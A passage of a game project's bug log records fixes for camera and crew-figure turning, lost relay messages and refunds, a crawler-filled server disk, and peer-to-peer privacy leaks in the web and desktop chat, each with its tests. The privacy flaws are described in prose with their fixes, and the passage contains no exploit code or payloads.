  sprinkler at 10 s took 5.0167 health at 30 and 5.0018 at 240 against the 5.0000 worked by
  hand (each frame burned at its starting intensity), and a fire burning out 4 s of fuel took
  4.0033 and 4.0005 (it burned its whole last frame past its fuel). All exact now at both
  rates, with `fire::tests::a_burn_split_into_many_steps_is_the_same_burn` on the step itself.
- The whole-course runs are ignored by default; run them with
  `cargo test --features native --lib -- --ignored frame_rate_tests`.

## BUG-165: the rig's scripted walk walks backwards and never turns the camera (FIXED next release, found 2026-10-05)

**Seen:** the operator, watching a co-presence rig run on his screen: "the walk through that
you're showing is walking backwards instead of forwards", and "It doesn't actually look like
the camera rotates at all while walking around. It seems like you're just using WASD instead
of also using the mouse movement."

**Cause:** the showcase `walk_to` verb ("x,y,z,yaw,pitch,speed",
`src/engine/move_check.rs`) set the camera's yaw and pitch to the walk's FINAL facing on every
frame while it moved the camera along its line. And the rig (`scripts/verify-copresence.js`
`walkRoute`) asked every point of a route for that one facing, the one the camera had before
the walk, so wherever a route headed anywhere else the camera slid sideways or backwards
through the ship without ever turning. The game's figure on the other players' screens did the
same, because the facing it sends is the camera's yaw.

**Fix (2026-10-05):**
- `walk_step` (`src/engine/move_check.rs`) walks it the way a person does with the mouse and W:
  it turns to face the way to the point, looking level, and walks on as the facing comes round
  (it stands and turns while 60 degrees or more off the way, keeps its whole pace within 15
  degrees, easing between, so it never crabs sideways at speed); at the point it turns where it
  stands to the facing asked for, and only then is the walk over (the probe's `moves.walking`,
  which the rig waits on, stays true through that turn). The line it walks is unchanged, so
  the routes the rig plans through the doors are walked exactly. The stride rule stays: a step
  is at most 0.1 s of walking and of turning.
- The turn is `crates/humanity-core/src/turning.rs`, new: the quickest turn that never goes faster than its rate and
  changes speed by no more than its acceleration, slowing in time to stop exactly on the
  heading (braking counted in whole frames, so no frame rate swings it past), and following a
  heading that moves from whatever speed it has. The camera turns with `LOOK`: at most 150
  degrees a second, reached in a quarter of a second, so a quarter turn takes about 0.8 s and a
  half turn about 1.4 s.
- The rig walks a route facing along it: each door is asked for "the way this leg walks",
  level (`routeFacings`, `walkYaw` in `scripts/lib/copresence-judge.js`), and only the last
  point for the facing wanted there. The meeting walk now ends facing the line the walker
  walks (MEET_POSE's yaw), so the `cam` turn after it only stands the camera exactly there.
- Checked, and nothing to change: no rig judge reads the camera's facing during one of the
  game's walks. The pass judge's view check (`judgeCopresence`) reads the camera only while
  the game stands parked for the walker's pass, the crew look is judged after the turn to
  CREW_POSE, the nameplate check uses the parked meeting yaw, and `judgeWalks` and
  `turnInPlace` compare positions. Every walk's wait (its walking time plus 15 s) covers the
  turns, at most about 1.5 s at each end.

**Tests:** `src/engine/move_check.rs`, on one walk whose route heads opposite to its final
facing (from looking along +x and 17 degrees up, 20 m along +z, asked to end looking back
along -z and 23 degrees down), all three seen red on main (0f8b30944):
- `the_rig_faces_the_way_it_walks`: "0.02 s into the walk it moved 0.100 m while looking
  180.0 degrees away from the way it walked".
- `the_rig_turns_to_the_asked_facing_only_after_it_arrives`: "the walk was over the frame it
  reached the point, looking 180.0 degrees away from the way it walked: it never turned there".
- `the_rig_turns_no_faster_than_a_person`: "frame 1 turned the camera at 5400 degrees a
  second; a person turns at most 150".
- `a_long_frame_never_makes_a_long_stride` guards the stride rule (green before too).
- `crates/humanity-core/src/turning.rs`: the turn keeps its limits and lands on its heading at 240, 60 and 30 frames
  a second and at the 0.1 s cap, goes the short way round, follows a heading that moves, and
  caps a long frame.
- `scripts/tests/copresence-judge.test.js` "walks: a route faces along its legs and turns to
  the asked facing only at its end", seen red: every point of a 3-point route was asked
  `{ yaw: 3.14159, pitch: -0.05 }`.

**Rig legs to rerun:** `verify-copresence --plots`: every leg that walks the game (meet, the
crew look, guest_far, the jump's nudge, the teleporter's step off, walk_away, editorjump,
walk_away2). Not booted here.

## BUG-166: crew figures turn in a snap, and one that stops can snap back to an old facing (FIXED next release, found 2026-10-05)

**Reported as** every crew figure facing +z whichever way it walks: the relay's chore AI
moves crew members (`step_toward`, `src/relay/handlers/game_state.rs`) and never sets their
rotation. **Checked:** the game already turned each crew figure along its path, at each relay
update (the NpcUpdate arm of `src/net/sync.rs`, since 2026-07-01), so a crew member walking
+x or -z was drawn facing it. A new test of that is green on main. What was wrong:
- An update that did not move the figure kept its last turn and started it again. The relay
  repeats where a crew member stands in its arrival, chore-done and next-chore updates, so a
  figure whose walk lasted one update (a chore half a metre from the last) snapped back to the
  facing it had before that walk, then turned again.
- Every turn took the half second of the position's interpolation, whatever its size: a turn
  back went at 540 degrees a second at its middle, a turn of ten degrees at 30 degrees a second.

**Fix (2026-10-05):** each crew figure faces the way it is DRAWN walking, worked out every
frame from its own motion (`RemoteNpc::heading`, the floor direction of the step it is drawn
across, and `RemoteNpc::facing`, turning toward it with `turning::BODY`: at most 360 degrees a
second, reached in a fifth of a second, a half turn in about 0.7 s). Standing still it keeps
the way it last walked. Facing is cosmetic, so it stays on each screen and is never sent: the
wire is unchanged, the relay still sends where a crew member is.

**Tests** (`src/net/sync.rs`, a crew member walked the way the relay walks one, an update
every half second at 1.1 m/s, drawn at 60 frames a second, its facing read off the figure
`crew_figure_parts` builds):
- `a_crew_figure_faces_the_way_it_walks`: walking east it faces east, walking north (-z)
  north. Green on main too (above), kept as the guard.
- `a_crew_member_that_stops_keeps_its_last_facing`, seen red on main (0f8b30944): "0.52 s in,
  standing still, the figure faced 89.7 degrees away from east, the way it last walked".
- `a_crew_figure_turns_round_smoothly`, seen red on main: "2.25 s in the figure turned at 539
  degrees a second; a person turns on the spot at 360".

**Other players' figures, checked for the same fault:** a player's figure faces the yaw their
client sends (`player_face`), their camera's. A person walking with W walks the way they look,
so they are drawn facing forward; walking back with S or sideways with A and D they are drawn
moving backwards or sideways, because they are (there is no walking animation yet to show a
step back or aside). Driving goes where the driver looks. The one path that drew a walking
player facing the wrong way was the rig's own walk, BUG-165 above, now fixed. The scripted
second player (`scripts/second-player.js`) faces its own velocity (`facingQuat`), so it never
walks backwards, but it turns in one update: at each end of its line, and at each corner of
its route, its figure turns round in the 1/15 s between two updates. That is the same snap as
the crew's, left as it was (it is the rig's walker, and no judge reads its facing); the fix
would turn its facing toward its velocity with the same limits.

**Rig legs to rerun:** `verify-copresence --plots`, the crew look (`crew_seen` counts the amber
body under a name in crew.png, and the figures now stand turned along their walks); the other
crew judges read positions only. Not booted here.

**Left:** the crew's position still eases to a stop at every update (a smooth step over the
half second between two of them), so a walking crew member slows and speeds up twice a
second, the stop-go `SnapshotBuffer` fixed for players (2026-10-02).

## BUG-167: a game that lost a relay message about the shared world's pieces never put it right without a rejoin (FIXED next release, found 2026-10-05)

**Found by** the review of ship homes increment 5 ("building only on your own plot"), finding
1 (medium), reading the code on inc5-integration (d6c327c62). Not seen on screen: the
increment had not been released.

**Cause:** when a socket falls behind the relay's send queue, the relay skips what it missed
and keeps the connection open (`src/relay/relay.rs` `recv_skipping_lag`: about 1.4 s of slack
with a dozen players moving, 6 s with two or three). A game could therefore lose any message
about the pieces the server keeps without a word, and `src/engine/shared_build.rs` asked for a
frame's list again only after a gap in its `seq` or a build left unanswered. So:
- **Case A, a lost take-down (`game_unbuilt`)** with nothing else changing on that plot: the
  game kept drawing the wall, solid; F on it was answered `no_such_piece`, the game said "Wood
  Wall not taken down: it is already gone." and the wall stayed. It healed only on the next
  change there, a 300 m walk away and back, or a rejoin.
- **Case B, a lost part (or all) of a frame's list at the join:** the frame never got a list,
  and every later piece built there was ignored, the player's own included (its answer settled
  the build without drawing it): on your own plot you spent materials and saw nothing all
  session.

**Fix (2026-10-05):**
- The game asks for a frame's whole list again (`game_pieces_request`, one a second, the
  relay's limit) whenever it may have lost one of that frame's messages: news about a frame it
  holds no list of (`SharedBuild::step`); a list whose other parts have not come
  `shared::PARTS_WAIT_S` (3 s) after its first (`parts_overdue`; every part of a list leaves the
  relay together); and a take-down the relay answers `no_such_piece`, whose piece also comes
  down here at once (`refused`).
- **A check every 5 s** (`shared::CHECK_INTERVAL_S`): the relay sends each player in the shared
  world, with its `game_time_sync`, a new message `game_pieces_check` naming every frame in
  their view with its `seq`, and their ranks as they stand now (`src/relay/handlers/
  shared_build.rs` `send_checks`, called from the time sync's loop in `src/relay/mod.rs`). It is
  built and sent under the world's lock, in order with the frames' news, so a frame the game
  holds at another `seq`, or holds no list of, lost a message (its list is asked for), and a
  frame the game holds that the check does not name left the view without the word reaching it
  (it is forgotten). A list still arriving in parts at the check's `seq` is left to its parts.
  The ranks in it are BUG-167's companion fix, the review's finding 5: a rank given or taken
  away mid-session reached the game only at the next welcome, so a new shipwright was refused
  at their own crosshair until they rejoined.
- The relay answers a list asked for a frame out of the asker's view with the list and then
  `game_frame_out_of_view` (it used to send `game_frame_out_of_view` alone), so a build or
  take-down whose answer was lost can always be settled (BUG-168).

**Wire change (both sides, `crates/humanity-systems/src/construction/shared.rs`):** new relay-to-game message
`game_pieces_check {frames: {"plot:p1": 4, ...}, ranks: {can_edit_ship, take_down_any}}`
(`FromRelay::Check`, `msg::PIECES_CHECK`), every 5 s; and `game_pieces_request` for a frame out
of view is answered with `game_pieces` (all parts) followed by `game_frame_out_of_view`. A game
older than this ignores the check (unknown types fall through), and reads the extra list
followed by the out-of-view word correctly.

**Tests**, each seen red on inc5-integration (d6c327c62):
- `src/engine/shared_build_tests.rs` `a_lost_message_is_put_right_by_the_next_check` (case A,
  a lost list and a lost out-of-view word): "the check asked for nothing", left `[]`.
- `f_on_a_piece_already_gone_takes_it_down_and_asks_for_its_frame` (case A at the crosshair):
  "the wall the server no longer keeps still stands: left: [(7, \"plot:p1\", true)]".
- `a_list_whose_last_part_was_lost_is_asked_for_again` (case B): "3.5 s after its first part,
  p1's list was never asked for again", left `[]`.
- `news_about_a_frame_with_no_list_asks_for_its_list` (case B, the player's own build): "news
  about p1, which has no list, never asked for it", left `[]`.
- `a_rank_given_mid_session_reaches_the_gate` (finding 5): "the check's rank never reached the
  gate", left `Refused("the ship's shared spaces are built by people this server has given that
  rank")`, right `Shared("zone:commons")`.
- `src/relay/features.rs` `a_list_asked_for_a_frame_out_of_view_comes_then_the_word_that_it_is_out_of_view`:
  "p12's list never came: [(\"game_frame_out_of_view\", \"plot:p12\")]".
- New code, each seen red with its guarded line removed (recorded in its comment):
  `each_check_names_the_frames_in_view_with_their_seq_and_the_ranks_as_they_stand` (the ranks
  left out of the check), `src/relay/handlers/shared_build_tests.rs`
  `the_check_goes_out_with_the_time_sync` (the `send_checks` line taken out of the time sync's
  loop), `a_list_still_arriving_at_the_checks_seq_is_left_to_its_parts`, and the contract's
  `the_wire_messages_have_exactly_the_contract_fields` (its new row for the check).

**Not booted here:** the proof rig (`just verify-shared-build`) and the co-presence rig are the
orchestrator's to rerun on the merged build. The rig's walker (`scripts/second-player.js`)
logs no line for the new check and needs none.

## BUG-168: a build or take-down could be paid back twice, or never, across a disconnect, a Respawn or a lost answer (FIXED next release, found 2026-10-05)

**Found by** the review of ship homes increment 5, finding 2 (low-medium), reading the code on
inc5-integration (d6c327c62). Materials are counted by the game (the relay holds no inventories
yet, increment 8), so this is about their integrity: a refund must happen exactly once.

**Cause** (`src/engine/shared_build.rs`): the only refund for a take-down was its answer
(`took_down`), but leaving the shared world (`leave()`, every Respawn, every dropped socket)
cleared the take-downs waiting for an answer, and `timeouts` dropped them after 10 s. F on your
own wall, then Respawn or a socket drop inside the round trip: the relay deleted the row, its
answer arrived after `leave()`, and the planks were gone for good. And while out of the shared
world, `give_up_unanswered` gave back every build sent and unanswered for 20 s, though the relay
may have kept it: E, the socket drops before `game_built`, the reconnect takes over 20 s: the
planks came back AND the next welcome's list showed the piece as yours. In a session, a build
whose frame's list never came was also given back on a timer, with the same risk.

**Fix (2026-10-05):** every build and take-down sent settles exactly once, and never on a timer:
- by its answer (`req_id`), whenever it comes, in a session or out of one: `leave()` now keeps
  the builds AND take-downs waiting (a Respawn steps out and in on the same connection, so the
  answer still arrives); only what was never sent is given back (builds) or dropped
  (take-downs) on leaving;
- or, when that answer is lost, by its frame's next list known to come after the relay handled
  it (asked for after `shared::PENDING_TIMEOUT_S`, or in a later session; `settle_by_list`): a
  build the list holds as ours, matched by its blueprint as well as its box, was kept and stays
  paid for; one it does not hold was not kept, and its materials come back; a take-down whose
  piece the list lacks was done, and the piece's materials come back to the player who took it
  down; one whose piece still stands was not, and the player is told ("Wood Wall not taken down:
  the server never said it came down.");
- with no list after `PENDING_TIMEOUT_S`, the game asks again rather than guessing; the relay
  now answers a list asked for a frame out of view (BUG-167's wire change), so a request is
  settled wherever the player stands, a Respawn having put them at their door;
- someone else's take-down of a piece we asked to take down settles ours on the spot, nothing
  back ("Wood Wall not taken down: it is already gone."), and the relay's `no_such_piece` answer
  then finds nothing to settle;
- requests are filed under the server they went to (`SharedBuild::server`,
  `home_plot::active_server_key`), so another server's lists never settle them, and what waits
  for one server holds up no spot (`waiting_at`) or piece number (`ask_take_down`) on another.

**Tests** (`src/engine/shared_build_tests.rs`), each seen red on inc5-integration (d6c327c62):
- `a_take_down_the_relay_did_gives_back_once_across_a_respawn_and_a_lost_answer`: "the relay
  took 7 down and its answer came after the step out: its planks are gone", left `[]`, right one
  `TransferOp` of 6 Wood Planks. It also settles a take-down whose answer was lost (the next
  welcome's list lacks the piece: 6 planks back, once) and one the relay did not do (the list
  still holds the piece: nothing back, the player told), and checks a late duplicate answer and
  another list give nothing more.
- `a_build_the_relay_kept_is_never_given_back_however_long_the_reconnect`: "25 s out of the
  shared world gave back builds the relay may have kept", left three `TransferOp`s of 6 planks,
  right `[]`. It also settles the three builds by the reconnect's list: the one it holds as ours
  stays paid for, the one it lacks and the one whose box holds a different piece of ours (a Wood
  Wall with Window, so the relay refused it as occupied) come back once each.
- `src/relay/features.rs` `a_list_asked_for_a_frame_out_of_view_comes_then_the_word_that_it_is_out_of_view`
  (above, BUG-167) is what lets a request in a frame out of view settle.
- New code, each seen red with its guarded line removed (recorded in its comment):
  `a_take_down_whose_answer_is_lost_is_settled_by_the_list_asked_for_later` (a lost answer with
  no rejoin; take-downs left out of `timeouts`), `someone_elses_take_down_first_settles_ours_and_nothing_is_paid_twice`
  (`beaten_to_it` not called: the planks paid twice), and
  `a_request_waits_for_the_server_it_went_to` (the server left out of `settle_by_list`).
- `what_waits_for_another_server_holds_nothing_up_here`, seen red before `waiting_at` and
  `ask_take_down` looked only at this server's requests: "a build waiting for the first server
  held up the same spot on this one" (E there did nothing, and F on that server's piece of the
  same number was never sent).

**Left:** a request whose answer is lost and whose game is closed before it settles is never
settled (nothing about pending requests is saved); and a take-down whose answer was lost, of a
piece someone else took down first while the news of THEIR take-down was lost too, gives back
once more than it should (the list cannot tell whose take-down removed the piece; when that news
does arrive, `beaten_to_it` settles ours with nothing back). Both need the relay to hold
inventories (increment 8) to close for good.

## BUG-169: a crawler filled the VPS disk through the git mirror's archive downloads; two relay deploys failed and the live relay was left running a deleted binary (guard FIXED in the repo, VPS steps pending, found 2026-10-09)

**What happened.** Between 17:00 and 20:00 UTC on 5 October the VPS disk went from 57% to 89%,
then to 100% by 02:00 on the 6th, and stayed full for about 22 hours. The cause was
`/var/lib/forgejo/data/repo-archive`: a crawler (user agent `ShapBot/0.1.0`, about 8,200 requests
to the git mirror on 6 and 7 October) walked commit pages on git.united-humanity.us and asked for
source archives (`.zip`, `.tar.gz`, `.bundle`) of many commits. Forgejo builds each archive on
disk and keeps it until its `archive_cleanup` cron, which runs at midnight and deletes archives
older than a day. The archives made before midnight on the 6th were deleted at 00:00 UTC on the
7th (100% to 45%, the directories under `repo-archive/1/` all changed between 23:52 and 00:14),
and the next night's cleanup took it to 40%. Nothing else on the disk moved: the release mirror
(34 GB, ten versions) and everything else add up to today's 44 GB.

**What it broke.**
- **Both relay deploys failed** (Deploy to VPS for v0.1464.0, run 37396051384, and v0.1464.1,
  run 37399491894): "could not write output to /opt/Humanity/target/release/deps/...: No such
  file or directory". The disk guard deleted `target/` at 88% while the v0.1464.0 build was
  compiling in it (01:44 UTC on the 6th), and the second deploy had no room.
- **The live relay runs a deleted file.** `/opt/Humanity/target` is gone; the relay process
  (`/opt/Humanity/target/release/HumanityOS (deleted)`) is still v0.1463.0 and keeps running only
  because the file stays open. Any restart (the watchdog, a crash, a reboot) finds no binary and
  the relay stays down: the same cascade as the 2026-05-21 incident. Increment 5's server side
  (shared building) never reached the server.
- **The git mirror stopped syncing** at 2026-10-05 21:44 UTC. Forgejo's queue database kept the
  "no space left on device" write error after space came back (`MirrorsIterate: write
  /var/lib/forgejo/data/queues/common/000001.log: no space left on device`, still logged at 20:24
  on the 9th with the disk at 40%). It needs a Forgejo restart.
- **73 "[Disk Guard]" alerts in #announcements**, one per 20-minute run from 5 October 23:43 to
  6 October 23:52 UTC: the guard re-posted its critical alert every run.
- **Release mirror files cut short** (the VPS copy only; GitHub's are whole, and the website and
  the in-app updater both download from GitHub): v0.1464.0's Windows exe, tar.gz and zip and its
  data manifest are 0 bytes, its macOS x64 zip is 310 MB of 383 MB; v0.1464.1's Windows tar.gz is
  28 MB, its zip and data manifest 0 bytes.

**Fixed in the repo** (`scripts/humanity-disk-guard.sh`; it reaches the VPS on the next deploy or
`just sync`, which install the guard from the repo):
- At the 88% threshold the guard now clears Forgejo's archive cache (regenerable), before it
  touches `target/`.
- It no longer deletes `target/` while `cargo` or `rustc` is running; it logs "RECLAIM deferred"
  instead.
- It posts the critical alert once per incident (a marker in `/run`) and one "back to N%" note
  when the disk recovers.
- At the threshold it logs one `WHERE:` line with the size of every folder that has filled this
  disk before, so the next incident's cause is in the journal. This one took an hour of
  reconstruction from directory change times because the guard only ever said "100%".

**Done on the VPS, 2026-10-09** (with the operator's go):
- The operator ran `just sync` (the redeploy).
- **Archives limited:** nginx now allows at most one archive request a minute for everyone
  together, burst 5, then 429. The git site's config is now in the repo:
  `scripts/nginx/git.united-humanity.us.conf`.
- **Forgejo:** it deletes each archive after 10 minutes (`[cron.archive_cleanup]` in
  `/etc/forgejo/app.ini`) and was restarted, which clears the stuck queue. The old
  `app.ini` and nginx file are in `/root/bug169/`.
- **No robots.txt change:** Forgejo's built-in robots.txt already asked crawlers to skip
  archives and per-commit pages, and the crawler ignored it.
- **Release files:** the nine cut-short v0.1464.x files were re-fetched from GitHub,
  each checked against GitHub's SHA-256, and the manifest regenerated.
- **#announcements:** the 73 "[Disk Guard]" alerts were removed. The rows were saved first to
  `/root/announcements-cleanup/disk-guard-73-removed-2026-10-09.json`.
- **The Watchdog's empty notices stop:** it posted "Relay recovered" 73 times with no outage
  before it, one for every deploy restart that failed a single health check. It now posts only
  after a confirmed outage (`scripts/humanity-relay-watchdog.sh`, the `suspect` case).

**Lesson.** The same as 2026-05-21, one directory over: the guard's trigger (disk percent) and
its cleanup (build cache, logs, release mirror) covered different things, so it deleted the
one cache the relay needed while the real cause sat untouched. Every service that writes a cache
to this disk needs its cache named in the guard, and the guard has to say what it measured.

## BUG-170: web chat's data sync answered anyone who opened a direct connection (FIXED next release, found 2026-10-09)

**What happened.** `web/chat/chat-p2p.js` keeps a data sync that copies local data between
devices over a direct (peer-to-peer) connection: the calendar, home records, home to-dos and
notes, notes, inventory, skills, quests, equipment, logbook, map pins and map areas
(`SYNC_STORES`). It was meant for "two trusted devices", but nothing checked who the peer was:
`handleDCOffer` accepted a direct-connection offer from any key (the relay forwards `dc_offer`
from anyone online), a `sync_offer` on that channel made `handleSyncFrame` send back the whole
bundle (`buildSyncBundle`), and a `sync_data` frame was merged into the browser's storage unasked
(`applySyncBundle`). So anyone online could read another web user's calendar, notes and map pins
(which can locate a real home), and plant entries in them. Found by the blocking and safe-mode
design's survey (`docs/design/blocking-and-safe-mode.md`, defect 3.7.1) and confirmed by reading.

**Fixed.** A sync frame is answered only when the peer's key is this identity's own key (every
device restored from the same recovery phrase has the same key). From anyone else it is ignored,
and the chat says so ("Ignored a data-sync request from ...: nothing was sent or changed"). Your
other device's data is merged only when this browser asked for it, and only after you confirm.
The Sync button offers only to your own devices.

**Test:** `scripts/tests/p2p-sync-own-devices.test.js` (in `just rig-tests`). Seen red against
the code before the fix: the stranger got `sync_accept` and `sync_data` with the calendar and map
pins, the stranger's entry was merged, and the Sync button offered to the stranger.

**Left (the safety work's increment 0):** both clients still accept a direct-connection offer
from anyone, which hands over the device's network address (defects 3.7.1 and 3.7.2); contact
cards and group messages carried on it verify their own signatures.

## BUG-171: web chat showed your network address to people you never chose (FIXED next release, found 2026-10-09)

Three ways, all found by the blocking and safe-mode design's survey
(`docs/design/blocking-and-safe-mode.md`, 3.7.1, 3.7.2, 7.1 item 5) or while fixing it:

1. **Anyone could open a direct connection.** `handleDCOffer` (`web/chat/chat-p2p.js`) answered
   every direct-connection offer the relay forwarded, so anyone online could learn your address
   (a rough location and your internet provider) without a call, and open a channel to you. Now
   `mayAnswerDirectOffer` answers only your own devices, contacts you added, members of your P2P
   groups, the person in your accepted call, and people in your voice room; anyone else gets no
   answer at all. The features that open direct connections reach only those people anyway.
2. **A caller could get your microphone before you pressed Accept.**
   `handleWebrtcSignalMessage` (`web/chat/chat-voice-calls.js`) took a call offer from someone
   who was only ringing you, and `handleOffer` turned the microphone on and answered while the
   incoming-call screen was still asking. A modified client could get your address, and your
   voice if the site already had microphone permission. Call signals now count only once the
   call is accepted; both shipped clients send their offer only after the accept, so real calls
   are unchanged.
3. **Link-preview pictures loaded from the linked site**, which showed every reader's address to
   it (`link_previews` in `web/chat/app.js`). Now only pictures this site serves load by
   themselves; any other waits behind a "Load picture" button naming the site.

**Tests:** `scripts/tests/p2p-direct-offers.test.js` (7) and
`scripts/tests/link-preview-pictures.test.js` (5), in `just rig-tests`, each seen red against the
code before the fix and with each fix line undone one at a time.

**Left:** the desktop app's side (answers to direct connections, Google contacted on every
connection, pictures from any site) is the native half of the same step.

## BUG-172: the relay told strangers what privacy settings promised to hide (FIXED next release, found 2026-10-09)

Found by the blocking and safe-mode design's survey (`docs/design/blocking-and-safe-mode.md`,
3.7.3 to 3.7.5):

- **Hidden online status leaked.** `handle_voice_call`, `handle_webrtc_signal` and
  `handle_trade_request` replied "User is not online." only when the target really was offline,
  so ringing someone who hides their presence (the default) showed whether they were connected.
  Now a hidden target's sender gets the same reply whether they are connected or not: the one an
  online target gives (no reply to a ring or a connection signal; a trade request is created, and
  a hidden person who is offline finds it in their trade list). `may_report_offline`. The cost: a
  sender can tell someone hides their status, which is the default and says nothing about them.
- **A group creator could add anyone without asking.** The P2P group roster accepted a creator's
  `group_member_v1` admit for any subject, and `/api/v2/groups?pubkey=` then listed the group as
  theirs. Now a creator's admit counts only while the subject's own latest signed word on the
  group is a join (a later self-leave takes it back): `subject_wants_in` in `groups_p2p.rs`.
  Shipped clients join by ticket, which is unchanged.
- **Trade requests were an unlimited free-text channel** to anyone online, stored as plain text.
  Now a request without the target's friendship certificate (a new optional `friend_cert`,
  checked statelessly like messages) spends from the same daily budget as message knocks (per
  sender, as knocks are: a per-pair counter would be a social graph again), and its note is cut
  to 80 characters; admins and mods are exempt, as for messages.
- `/api/turn-credentials` no longer lists `stun:<host>:3478`, where nothing has listened since
  coturn was removed (2026-08-07).

**Tests:** `reach_tests` (3) in `msg_handlers.rs`, two in `groups_p2p.rs`, and
`turn::no_stun_entry_points_at_the_relay`, each seen red with its fix turned off.

**Left, on the clients:** both clients reject a ring automatically when already in a call, which
tells the caller a hidden person is online; neither sends `friend_cert` on trade requests yet, so
friends' trade notes are cut to 80 characters too until they do. Not changed and noticed: the
limit of 10 active trades counts trades you received, so strangers' pending requests can stop you
starting your own.

## BUG-173: the desktop app showed its network address to anyone who asked, to Google on every connection, and to any website a picture link named (FIXED next release, found 2026-10-09)

The native half of BUG-171, found by the blocking and safe-mode design
(`docs/design/blocking-and-safe-mode.md`, 3.7.2, 3.7.6, 7.1 item 1) and confirmed by reading:

- **Anyone online** could get the device's address: it answered every direct-connection offer
  (`cmd_signal` to `on_offer` in `src/net/webrtc.rs`; `frame_ws_poll.rs` passed every `dc_*`
  signal through). Now an offer is answered only from our own key, a friend (we still follow them
  AND hold their certificate naming us, so unfollowing also closes this), a member of a P2P group
  we are in, the person in our call, someone in our voice room, or the person the Dev tools P2P
  test targets: `dc_offer_reason` gathers the facts, `direct_offer_reason` decides, and the WebRTC
  thread drops any offer that arrives without a reason. Voice-room offers are taken only for the
  room we are in (`voice_signal_wanted`; 1:1 calls arrive by another path and are unchanged).
- **Google** was asked for the address on every chat connection (the WebRTC manager starts on
  connect and sent STUN until it learned its address). Now STUN goes out only while a direct
  connection is being made (`stun_request_due`); the address reaches the peer as a late candidate.
- **Any website** a post or DM named got the reader's address: pictures loaded by themselves
  (`extract_image_urls`, `resolve_url` in `image_cache.rs`). Now only the server's own pictures do
  (`route_image`, comparing host and port with the `url` crate, so `own@evil` tricks, subdomains
  and other ports count as another site); any other shows "Picture from <host>. Click to load it."
  and "Loading this shows <host> your network address." Relative `/uploads/` paths now resolve
  against the server that delivered the message.

**Tests:** `net::webrtc::who_we_answer_tests`, `engine::frame_ws_poll::dc_offer_tests`,
`gui::widgets::image_cache::route_tests` (10), each seen red against its reverted fix line.

**Not yet seen in a running app:** the placeholder's look; whether the first call between two
home networks connects as reliably now that the public address arrives a moment after the offer;
a packet capture showing no traffic to Google in a chat-only session. **Left:** Google is still
the STUN server once a call starts (design 7.4 step 2); group and call peers still see each
other's address.

## BUG-174: the library test program stopped linking on Windows, failing `just verify` (WORKED AROUND 2026-10-09)

**2026-10-24: no longer reached.** With line-tables-only debug info for our crate and none for the
dependencies (Cargo.toml, 41e1e8b3f), `scripts/build-ab/linker-ab.js` linked the test program
WITH its debug file under link.exe: a 446 MB PDB, no LNK1318 (it failed at 1,084,010,496 bytes).
The /DEBUG:NONE link in `scripts/lib-tests.js` stays as a harmless speed-up.

**What happened.** `cargo test --features native --lib` failed to link with
"LNK1318: Unexpected PDB error; LIMIT (12)", so `just verify` failed before running a test.
Linux CI was never affected (it writes no PDB), and the same tests linked on 2026-10-05. The
debug file (PDB) of the failing link was 1,084,010,496 bytes.

**What it was not (each measured that day):**
- the PDB's size: with `debug = "line-tables-only"` for every test build it fell to 487 MB and
  the link still failed;
- the number of object files: about 2,300 across the crate and its 517 libraries;
- `strip = "debuginfo"` in the test profile: rustc's MSVC link passes `/DEBUG` regardless, so
  nothing changed;
- a stuck `mspdbsrv.exe` (none was running).

Which internal limit Microsoft's PDB writer hits is still unknown.

**Worked around.** `scripts/lib-tests.js` (and `just test-lib`) builds the library's test program
with `cargo rustc --features native --lib --profile test -- -C link-arg=/DEBUG:NONE`, so this one
link writes no PDB and no dependency rebuilds, then runs it from the package root. `just verify`,
`validate-data`, `snapshots` and `snapshot` go through it. First run: 3,367 passed, 0 failed. The
cost: a panicking test's stack trace shows addresses instead of names; an assertion failure still
names its file and line. Release builds keep their PDB. Found by the desktop safety job, which hit
it in its worktree and used this same command.

**If it matters later:** linking test builds with LLVM's linker (`rust-lld`), which writes its own
PDBs, might remove the limit; not tried.

**Build-speed review, 2026-10-23: rust-lld still NOT measured, now scripted.** `node
scripts/build-ab/linker-ab.js b` (after `node scripts/build-ab/ab-debug.js b` has built its target
folder) relinks the test program with link.exe and with `rust-lld.exe` (it ships in the toolchain:
`lib/rustlib/x86_64-pc-windows-msvc/bin/rust-lld.exe`), with `/DEBUG:NONE` and with the debug file,
and records each link's time (`-Z time-passes`, `link_binary`), the PDB's size and any LNK error in
`target\build-ab\linker-ab-b.log`. It could not be run that day: fourteen compiles of our crate from
twelve worktrees held about 102 GB of commit with 0.6 GB of physical memory free, and a link timed
then measures the paging. Adopt rust-lld (`linker = "rust-lld.exe"` under
`[target.x86_64-pc-windows-msvc]`) only if it links faster AND a release exe built with it passes
`just verify-runtime`; if it also links the test program WITH its PDB, `scripts/lib-tests.js` can drop
`/DEBUG:NONE` and test backtraces get their function names back. Record the result here either way.

## BUG-175: the web chat asked for the federated server list in an endless loop when it failed (FIXED next release, found 2026-10-09)

`renderServerList` (`web/chat/chat-ui.js`) fetched `/api/federation/servers` whenever the list
was not loaded yet and redrew itself after every fetch, failed or not. A failed fetch left the
list "not loaded", so the redraw fetched again at once: a 404 or an unreachable server became an
unbroken stream of requests from every open chat tab, against our own server (the Block build's
test looped on it, and in the browser it sent thousands). Also, with no one-at-a-time guard, the
two redraws the page makes while loading each sent their own request.

**Fixed.** One request at a time; the list redraws only when it arrived; after a failure the next
request waits 30 seconds, doubling to at most 10 minutes, and a success resets the wait; adding a
server clears the wait so its refresh still happens.

**Test:** `scripts/tests/server-list-backoff.test.js` (in `just rig-tests`), seen red against the
old file: 51 requests where 1 was expected, and 2 at load where 1 was expected.

## BUG-176: the desktop report dialog hid its note, "Also block them" and the Send button (v0.1472.0, FIXED next release, found 2026-10-10)

The help outside this server (design 10e-ii) can make the report dialog taller than a small
window, so its build wrapped the dialog's body in a ScrollArea capped at the screen height. An
egui window does not grow to fit a ScrollArea: it kept a short height, and everything after the
scroll area, the note box, "Also block them" and the Send and Cancel buttons, was clipped, on
every report, not only the tall ones. Every test passed, because none looked at the rendered
dialog; the headless snapshot (`report_dialog.png`) showed it the first time anyone read it.

**Fixed.** A new `widgets::dialog_scrolling` (`src/gui/widgets/dialog.rs`): the window itself
scrolls, and is held to the height its content took last frame, up to the screen less a margin.
A short report shows whole, as before; a long one fits the screen and scrolls down to Send. The
report dialog uses it and no longer has an inner ScrollArea.

**Test:** `gui::widgets::dialog::tests::a_scrolling_dialog_fits_its_content_and_stays_on_screen`
(a 700 px body fits on a 1,000 px screen; a 2,000 px body stays on it), seen red without the
measured height: a 468 px window. Both report-dialog snapshots were rendered and read.

**Lesson:** a merged GUI change gets its snapshot rendered and READ before release, not just
compiled; "the snapshot fixture compiles" is not evidence that the page draws.

